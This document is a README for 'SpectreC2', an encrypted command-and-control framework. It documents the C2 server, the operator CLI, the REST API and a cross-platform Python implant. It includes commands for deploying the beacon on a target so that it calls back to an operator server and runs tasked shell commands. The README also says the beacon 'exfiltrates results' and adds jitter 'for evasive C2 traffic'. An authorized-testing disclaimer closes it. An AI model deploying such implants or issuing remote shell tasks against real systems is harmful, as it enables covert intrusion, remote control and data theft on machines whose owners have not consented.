<div align="center">

# 👻 SpectreC2

**Encrypted command & control framework with AES-256-GCM beaconing, multi-platform implants, and REST API**

![Python](https://img.shields.io/badge/python-3.9%2B-blue?style=flat-square&logo=python)
![Version](https://img.shields.io/badge/version-1.0.0-red?style=flat-square)
![License](https://img.shields.io/badge/license-MIT-green?style=flat-square)
![Platform](https://img.shields.io/badge/platform-cross--platform-lightgrey?style=flat-square)

```
  ╔═══════════════════════════════════════════════════════╗
  ║                                                       ║
  ║     ███████  ██████  ███████  ██████  ████████ ██████  ║
  ║     ██      ██      ██      ██         ██    ██   ██ ║
  ║     ███████ ██      █████   ██         ██    ██████  ║
  ║          ██ ██      ██      ██         ██    ██   ██ ║
  ║     ███████  ██████  ███████  ██████    ██    ██   ██ ║
  ║                                                       ║
  ║     Encrypted Command & Control Framework             ║
  ║                                                       ║
  ╚═══════════════════════════════════════════════════════╝
```

</div>

---

## Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Architecture](#architecture)
- [Quick Start](#quick-start)
- [API Documentation](#api-documentation)
- [Example Usage](#example-usage)
- [Project Structure](#project-structure)
- [Screenshots](#screenshots)
- [License](#license)
- [Credits](#credits)

---

## Overview

**SpectreC2** is a lightweight, encrypted command-and-control framework designed for operational security engagements. All communications between the server, client, and implants are encrypted using **AES-256-GCM** with per-message nonces and optional HMAC-SHA256 integrity verification.

The framework consists of three core components:

| Component | Description |
|-----------|-------------|
| **C2 Server** | HTTP/JSON REST API server. Manages beacons, tasks, listeners, and persistence via SQLite. |
| **Admin Client** | CLI-based operator console. Interactive shell, task dispatch, beacon enumeration. |
| **Implant** | Lightweight Python beacon. Registers, checks in, executes tasks, and exfiltrates results. |

---

## Features

- **AES-256-GCM Encryption** — All beacon data encrypted with 256-bit keys and 12-byte random nonces
- **HMAC-SHA256 Integrity** — Optional signing of messages to detect tampering
- **Multi-Platform Implants** — Python beacon runs on Windows, Linux, and macOS with zero native dependencies
- **REST API** — Full HTTP/JSON API for automation and integration
- **SQLite Backend** — Persistent storage of beacons, tasks, and listeners
- **Interactive Shell** — Inline shell sessions with output streaming
- **Listener Management** — Create and manage multiple C2 listeners dynamically
- **Configurable Beaconing** — Adjustable sleep intervals and jitter for evasive C2 traffic
- **Integrity Checks** — Beacon reports user integrity level (admin/user)
- **CORS Enabled** — Cross-origin support for web-based admin panels
- **Single-File Implant** — The beacon can run as a standalone script with no pip install

---

## Architecture

```
┌─────────────────┐      AES-256-GCM       ┌──────────────────┐
│                  │ ◄───────────────────► │                   │
│   Admin Client   │      REST API          │    C2 Server      │
│   (CLI / Web)    │                        │   :8443 /api/*    │
│                  │                        │                   │
└─────────────────┘                        └────────┬──────────┘
                                                    │
                                          ┌─────────┴──────────┐
                                          │                     │
                                          │    SQLite (data/)   │
                                          │  beacons / tasks    │
                                          │  listeners          │
                                          └─────────────────────┘
                                                    ▲
                                                    │ AES-256-GCM
                                                    │ HTTPS polling
                                                    │
                                          ┌─────────┴──────────┐
                                          │                     │
                                          │  Implant / Beacon   │
                                          │  (Python, cross-    │
                                          │   platform)         │
                                          │                     │
                                          └─────────────────────┘
```

### Communication Flow

1. **Implant Registration** — Implant sends system fingerprint encrypted with AES-256-GCM to `/api/beacon/register`
2. **Beaconing (Check-in)** — Implant polls `/api/beacon/checkin` at a configurable interval with jitter
3. **Task Dispatch** — Operator sends commands via CLI or API to `/api/task/create`
4. **Task Execution** — Implant retrieves pending tasks, executes them, and sends results to `/api/beacon/result`
5. **Admin Auth** — Client authenticates via `/api/auth` to receive a session token

---

## Quick Start

### Prerequisites

- Python 3.9+
- `pip` (Python package manager)

### 1. Install Dependencies

```bash
pip install -r requirements.txt
```

> The only external dependency is `cryptography>=41.0.0` for AES-256-GCM. The beacon includes a fallback that also requires this library.

### 2. Start the C2 Server

```bash
python -m server.c2_server --host 0.0.0.0 --port 8443 --password spectre
```

The server generates a unique admin token on startup and prints it to the console.

### 3. Start the Admin Client

```bash
python -m client.c2cli http://127.0.0.1:8443 spectre
```

### 4. Create a Listener

```console
c2> listener default 8443
[+] Listener 'default' created
[+] Beacon key: aB3dEfGhIjKlMnOpQrStUvWxYz...
```

### 5. Deploy a Beacon

```bash
# On the target machine:
python beacon.py http://<server-ip>:8443 <key_b64> --sleep 5 --jitter 0.3
```

The beacon will register, begin check-ins, and appear in the admin client within seconds.

### 6. List Beacons and Issue Commands

```console
c2> beacons

  ID                             HOSTNAME           USER            OS                   LAST SEEN
  ------------------------------ ------------------ --------------- -------------------- -------------------------
  DESKTOP-abc123                 DESKTOP-ABC123     operator        Windows 10           2026-06-07T14:23:11

c2> task DESKTOP-abc123 shell whoami
[>] Task a1b2c3d4 sent to DESKTOP-abc123
```

---

## API Documentation

All endpoints return JSON. Requests and responses between beacons and the server are encrypted with AES-256-GCM outside of these payloads.

### Authentication

#### `POST /api/auth`

Authenticate as an operator and receive a session token.

**Request:**
```json
{
  "password": "spectre"
}
```

**Response:**
```json
{
  "status": "ok",
  "token": "abcdef1234567890abcdef1234567890"
}
```

> The token must be included as the `X-Token` header on all subsequent operator endpoints.

---

### Beacons

#### `POST /api/beacon/register`

Register a new beacon with system metadata.

**Request:**
```json
{
  "id": "DESKTOP-abc123-a1b2c3",
  "hostname": "DESKTOP-ABC123",
  "username": "operator",
  "os": "Windows 10",
  "arch": "AMD64",
  "internal_ip": "192.168.1.100",
  "external_ip": "1.2.3.4",
  "pid": 12345,
  "integrity": "admin"
}
```

**Response:**
```json
{
  "status": "ok",
  "beacon_id": "DESKTOP-abc123-a1b2c3"
}
```

---

#### `POST /api/beacon/checkin`

Beacon check-in. Returns pending tasks for execution.

**Request:**
```json
{
  "id": "DESKTOP-abc123-a1b2c3"
}
```

**Response:**
```json
{
  "status": "ok",
  "tasks": [
    {
      "id": "a1b2c3d4",
      "command": "shell",
      "args": "whoami"
    }
  ]
}
```

---

#### `POST /api/beacon/result`

Submit task execution results.

**Request:**
```json
{
  "task_id": "a1b2c3d4",
  "result": "DESKTOP-ABC123\\operator\n",
  "error": ""
}
```

**Response:**
```json
{
  "status": "ok"
}
```

---

#### `GET /api/beacons`

List all active beacons.

**Response:**
```json
{
  "beacons": [
    {
      "id": "DESKTOP-abc123-a1b2c3",
      "hostname": "DESKTOP-ABC123",
      "username": "operator",
      "os_info": "Windows 10",
      "internal_ip": "192.168.1.100",
      "external_ip": "1.2.3.4",
      "pid": 12345,
      "arch": "AMD64",
      "integrity": "admin",
      "first_seen": "2026-06-07T14:20:00+00:00",
      "last_seen": "2026-06-07T14:23:11+00:00",
      "active": 1
    }
  ]
}
```

---

#### `GET /api/beacons/{beacon_id}`

Get detailed information about a specific beacon.

**Response:**
```json
{
  "id": "DESKTOP-abc123-a1b2c3",
  "hostname": "DESKTOP-ABC123",
  "username": "operator",
  "os_info": "Windows 10",
  "first_seen": "2026-06-07T14:20:00+00:00",
  "last_seen": "2026-06-07T14:23:11+00:00",
  "active": 1
}
```

---

#### `GET /api/beacons/{beacon_id}/tasks`

List all tasks (past and present) for a beacon.

**Response:**
```json
{
  "tasks": [
    {
      "id": "a1b2c3d4",
      "beacon_id": "DESKTOP-abc123-a1b2c3",
      "command": "shell",
      "args": "whoami",
      "status": "completed",
      "result": "DESKTOP-ABC123\\operator\n",
      "error": "",
      "created_at": "2026-06-07T14:22:00+00:00",
      "completed_at": "2026-06-07T14:22:01+00:00"
    }
  ]
}
```

---

### Tasks

#### `POST /api/task/create`

Create a new task for a beacon. **Requires `X-Token` header.**

**Request:**
```json
{
  "beacon_id": "DESKTOP-abc123-a1b2c3",
  "command": "shell",
  "args": "whoami"
}
```

**Response:**
```json
{
  "status": "ok",
  "task_id": "a1b2c3d4"
}
```

---

### Listeners

#### `GET /api/listeners`

List all active listeners.

**Response:**
```json
{
  "listeners": [
    {
      "name": "default",
      "bind_host": "0.0.0.0",
      "bind_port": 8443,
      "protocol": "http",
      "created_at": "2026-06-07T14:15:00+00:00",
      "active": 1
    }
  ]
}
```

---

#### `POST /api/listener/create`

Create a new listener. Generates a unique AES-256-GCM key for beacon encryption. **Requires `X-Token` header.**

**Request:**
```json
{
  "name": "external",
  "host": "0.0.0.0",
  "port": 8443,
  "protocol": "http"
}
```

**Response:**
```json
{
  "status": "ok",
  "key": "aB3dEfGhIjKlMnOpQrStUvWxYz0123456789+/ABCDEFGH=="
}
```

> **Important:** The returned key must be embedded in the beacon at deployment time. Without it, the beacon cannot encrypt its communications.

---

## Example Usage

### Interactive Shell Session

```bash
# Terminal 1 — Start the server
$ python -m server.c2_server --host 0.0.0.0 --port 8443 --password spectre

  ╔══════════════════════════════════════╗
  ║         SpectreC2 v1.0               ║
  ║  Encrypted C2 Framework              ║
  ║══════════════════════════════════════║
  ║  Host: 0.0.0.0          ║
  ║  Port: 8443              ║
  ╚══════════════════════════════════════╝

[14:15:00] | INFO  | Listening on 0.0.0.0:8443
```

```bash
# Terminal 2 — Launch the admin client
$ python -m client.c2cli http://127.0.0.1:8443 spectre
[+] Authenticated

  SpectreC2 Client — type 'help' for commands
c2> listener default 8443
[+] Listener 'default' created
[+] Beacon key: aB3dEfGhIjKlMnOpQrStUvWxYz...
```

```bash
# Terminal 3 — Deploy a beacon on the target
$ python implant/beacon.py http://10.0.0.5:8443 aB3dEfGhIjKlMnOpQrStUvWxYz... --sleep 3 --jitter 0.2
[+] Beacon DESKTOP-abc123-a1b2c3 active
```

```bash
# Back in Terminal 2 — Interact with the beacon
c2> beacons

  ID                             HOSTNAME           USER            OS                   LAST SEEN
  ------------------------------ ------------------ --------------- -------------------- -------------------------
  DESKTOP-abc123                 DESKTOP-ABC123     operator        Windows 10           2026-06-07T14:23:11

c2> task DESKTOP-abc123 shell whoami
[>] Task a1b2c3d4 sent to DESKTOP-abc123

c2> shell DESKTOP-abc123
[*] Interactive shell to DESKTOP-abc123
[*] Type 'exit' to quit

c2@DESKTOP> ipconfig
[>] Task b2c3d4e5 sent to DESKTOP-abc123

c2@DESKTOP> systeminfo | findstr "OS"
[>] Task c3d4e5f6 sent to DESKTOP-abc123

c2@DESKTOP> exit
```

### Programmatic API Usage (Python)

```python
import requests

server = "http://127.0.0.1:8443"

# Authenticate
r = requests.post(f"{server}/api/auth", json={"password": "spectre"})
token = r.json()["token"]
print(f"Token: {token}")

# List beacons
headers = {"X-Token": token}
r = requests.get(f"{server}/api/beacons", headers=headers)
for b in r.json().get("beacons", []):
    print(f"  {b['id']} — {b['hostname']} ({b['internal_ip']})")

# Create a task
r = requests.post(f"{server}/api/task/create", headers=headers, json={
    "beacon_id": "DESKTOP-abc123-a1b2c3",
    "command": "shell",
    "args": "whoami"
})
print(f"Task ID: {r.json()['task_id']}")
```

### cURL Examples

```bash
# Authenticate
curl -s http://127.0.0.1:8443/api/auth \
  -X POST -H "Content-Type: application/json" \
  -d '{"password":"spectre"}'

# List beacons
curl -s http://127.0.0.1:8443/api/beacons \
  -H "X-Token: <token>"

# Create a task
curl -s http://127.0.0.1:8443/api/task/create \
  -X POST \
  -H "Content-Type: application/json" \
  -H "X-Token: <token>" \
  -d '{"beacon_id":"DESKTOP-abc123-a1b2c3","command":"shell","args":"whoami"}'

# Create a listener
curl -s http://127.0.0.1:8443/api/listener/create \
  -X POST \
  -H "Content-Type: application/json" \
  -H "X-Token: <token>" \
  -d '{"name":"external","port":8443}'
```

---

## Project Structure

```
SpectreC2/
├── crypto.py              # AES-256-GCM encryption module
├── requirements.txt       # Python dependencies
├── server/
│   ├── __init__.py
│   ├── c2_server.py       # HTTP/JSON C2 server (REST API)
│   └── database.py        # SQLite persistence layer
├── client/
│   ├── __init__.py
│   └── c2cli.py           # CLI admin client (interactive)
├── implant/
│   ├── __init__.py
│   └── beacon.py          # Cross-platform Python beacon
└── README.md
```

---

## Screenshots

### Server Startup
```
[Console output placeholder — server banner with host, port, and token]
```

### Admin Client — Beacon List
```
[Console output placeholder — tabular display of active beacons]
```

### Interactive Shell Session
```
[Console output placeholder — interactive shell commands and output]
```

---

## License

Distributed under the MIT License. See `LICENSE` for more information.

---

## Credits

**SpectreC2** was built for educational and authorized security testing purposes only.

- **Cryptography backend:** [cryptography.io](https://cryptography.io) — AES-256-GCM via `hazmat.primitives.ciphers.aead.AESGCM`
- **Inspiration:** Project Havoc, Covenant, Sliver, Mythic — the modern C2 landscape

---

<div align="center">

**Use responsibly. Only test systems you own or have written permission to assess.**

</div>
